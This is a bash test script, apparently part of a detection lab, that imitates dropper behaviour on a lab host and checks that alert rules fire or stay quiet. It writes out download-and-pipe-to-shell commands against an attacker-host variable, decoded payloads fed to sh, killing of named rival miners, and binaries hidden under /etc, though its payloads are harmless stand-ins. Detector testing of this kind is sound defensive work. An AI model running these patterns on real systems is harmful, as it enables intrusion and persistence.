#!/usr/bin/env bash
# Scenario 22 — what a dropper does once it is on a host (default: web1).
#   - code from a pipe, inside a script     -> proc.piped_shell
#   - the same on one command line           -> proc.lolbin
#   - rival miners killed by name             -> proc.kills_rivals
#   - a hidden program among system files      -> proc.hidden_exe
#   - the web server starts a dropped program   -> proc.service_dropped_exe
#     without a shell (web1 only)
# First the look-alikes, which must raise none of these. All the "payloads" are
# `true` and copies of `sleep`; the miners killed do not exist.
# Actions run via the operator channel, except those that need the network.
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"; source "$HERE/../lib.sh"
TGT="${TVX_TARGET:-web1}"; ASSERT_HOST="$TGT"; TIP="$(seg_ip "$TGT")"; ATKIP="$(seg_ip attacker)"
PORT=$((8600 + ${TIP##*.}))   # of its own: several hosts may run this at once
SFX="$(date +%s)"; RUN=/opt/tvx/lab22.sh
echo "[22] dropper  ->  proc.piped_shell / kills_rivals / hidden_exe / service_dropped_exe  ($TGT)"

script() { # script <commands>: run them from a file, sent on standard input, so
  # that no command line on the host ever holds them (proc.lolbin reads those)
  printf '%s\n' "$1" | op_ssh "$TGT" "sudo tee $RUN >/dev/null" 2>/dev/null
  op_sudo "$TGT" "bash $RUN >/dev/null 2>&1 </dev/null" 2>/dev/null || true
}
next() { lab_release "$TGT"; sleep 4; EX="$(snapshot_incidents)"; }   # past the cooldown

R=0; next
script "
  sh -c 'curl -s -m 3 http://$ATKIP:$PORT/ | sha256sum; sleep 3'
  sh -c 'echo dHJ1ZQo= | base64 -d | cat; sleep 3'
  (sleep 3; echo dHJ1ZQo=) | base64 -d | sh -c 'cat >/dev/null'
  for n in labjob1 labjob2 labjob3; do pkill -x \$n; done
  for n in xmrig minerd kinsing; do pgrep -x \$n; done
  mkdir -p /root/.labtools/bin; cp -L \"\$(command -v sleep)\" /root/.labtools/bin/labtool
  bash -c 'exec -a sleep /root/.labtools/bin/labtool 5'
  rm -rf /root/.labtools
"
echo "  on-host: checksummed a download, decoded data, killed jobs, looked for miners, ran ~/.labtools"
assert_quiet "benign/lolbin"       proc.lolbin       "$EX" 10 || R=1
assert_quiet "benign/piped_shell"  proc.piped_shell  "$EX" 0 || R=1
assert_quiet "benign/kills_rivals" proc.kills_rivals "$EX" 0 || R=1
assert_quiet "benign/hidden_exe"   proc.hidden_exe   "$EX" 0 || R=1

next
script "(sleep 5; echo dHJ1ZQo=) | base64 -d | sh"
echo "  on-host: a script decoded its payload into sh"
assert_fired "dropper/decoded" proc.piped_shell "$EX" || R=1

if tgt_has "$TGT" curl; then
  next
  # A server that takes its time, so that both ends of the pipe are there to see.
  op_ssh attacker "setsid bash -c '{ printf \"HTTP/1.0 200 OK\r\nContent-Length: 5\r\n\r\n\"; sleep 5; echo true; } | timeout 40 nc -l -N $PORT' >/dev/null 2>&1 </dev/null &"
  sleep 1
  script "curl -s -m 20 http://$ATKIP:$PORT/i.sh | sh"
  echo "  on-host: a script piped a download into sh"
  assert_fired "dropper/downloaded" proc.piped_shell "$EX" || R=1
else
  skip "dropper/downloaded" "no curl on this host"
fi

next
op_sudo "$TGT" "sh -c '(sleep 4; echo dHJ1ZQo=) | base64 --decode | /bin/sh' >/dev/null 2>&1" 2>/dev/null || true
echo "  on-host: the same on one command line"
assert_fired "dropper/one_line" proc.lolbin "$EX" || R=1

next
# (-x: the whole name, or pkill would match the shell that runs it)
script "for i in 1 2 3 4 5; do for n in xmrig minerd kinsing kdevtmpfsi; do pkill -x \$n; done; sleep 1; done"
echo "  on-host: killed four miners by name, none of them there"
assert_fired "dropper/kills_rivals" proc.kills_rivals "$EX" || R=1

next
op_sudo "$TGT" "mkdir -p /etc/.lab$SFX; cp -L \"\$(command -v sleep)\" /etc/.lab$SFX/labudev
  setsid bash -c 'exec -a sleep /etc/.lab$SFX/labudev 15' >/dev/null 2>&1 </dev/null &" 2>/dev/null || true
echo "  on-host: ran /etc/.lab$SFX/labudev"
assert_fired "dropper/hidden_exe" proc.hidden_exe "$EX" || R=1

if tgt_has "$TGT" /var/www/html/run.php; then
  next
  # (in /dev/shm: php-fpm may have a /tmp of its own)
  op_sudo "$TGT" "install -m 0755 \"\$(command -v sleep)\" /dev/shm/labdrop$SFX" 2>/dev/null
  op_ssh attacker "curl -s -m 6 'http://$TIP/run.php?p=/dev/shm/labdrop$SFX' >/dev/null" 2>/dev/null || true
  echo "  attacker: had the web server start /dev/shm/labdrop$SFX, with no shell between"
  assert_fired    "dropper/service"      proc.service_dropped_exe "$EX" || R=1
  assert_evidence "dropper/service_file" proc.service_dropped_exe dropped "/dev/shm/labdrop$SFX" || R=1
else
  skip "dropper/service" "no web server with run.php on this host"
fi

lab_release "$TGT"
op_sudo "$TGT" "pkill -x labudev; rm -rf /etc/.lab$SFX /dev/shm/labdrop$SFX $RUN" 2>/dev/null || true
exit $R
